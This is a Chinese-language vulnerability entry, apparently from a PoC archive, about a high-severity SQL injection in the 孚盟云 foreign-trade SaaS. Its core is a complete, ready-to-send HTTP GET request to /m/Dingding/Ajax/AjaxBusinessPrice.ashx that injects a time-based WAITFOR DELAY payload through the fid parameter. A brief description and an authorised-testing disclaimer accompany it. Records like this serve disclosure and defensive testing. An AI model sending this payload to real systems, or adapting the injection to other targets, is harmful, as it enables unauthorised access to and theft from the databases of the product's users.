---
title: 孚盟云AjaxBusinessPrice.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2024-04-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6740.html
biupoc_url: https://poc.biu.life/ti/DBlFohAi18i19uEjerJWmeLWD3bVffzzwq6RxnomQ2pm58fCcda12oII30A4mLHWaCp_EgIlC5MTbDDUubCN0S4IifaxJlP4YH4
references:
- https://www.ddpoc.com/DVB-2024-6740.html
---

# 孚盟云AjaxBusinessPrice.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DBlFohAi18i19uEjerJWmeLWD3bVffzzwq6RxnomQ2pm58fCcda12oII30A4mLHWaCp_EgIlC5MTbDDUubCN0S4IifaxJlP4YH4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2024-04-11
- **PoC 状态**：Public

## 描述

上海孚盟软件有限公司是一家外贸SaaS服务提供商，也是专业的外贸行业解决方案专业提供商。上海孚盟软件有限公司孚盟云存在SQL注入漏洞。攻击者可利用漏洞获取数据库敏感信息。

## PoC

```http
GET /m/Dingding/Ajax/AjaxBusinessPrice.ashx?action=GetBmailByFid&fid=-1';WAITFOR+DELAY+'0:0:8'-- HTTP/1.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2024/2024_孚盟云ajaxbusinessprice-ashx-sql注入漏洞.http`](../../pocs/2024/2024_孚盟云ajaxbusinessprice-ashx-sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6740.html
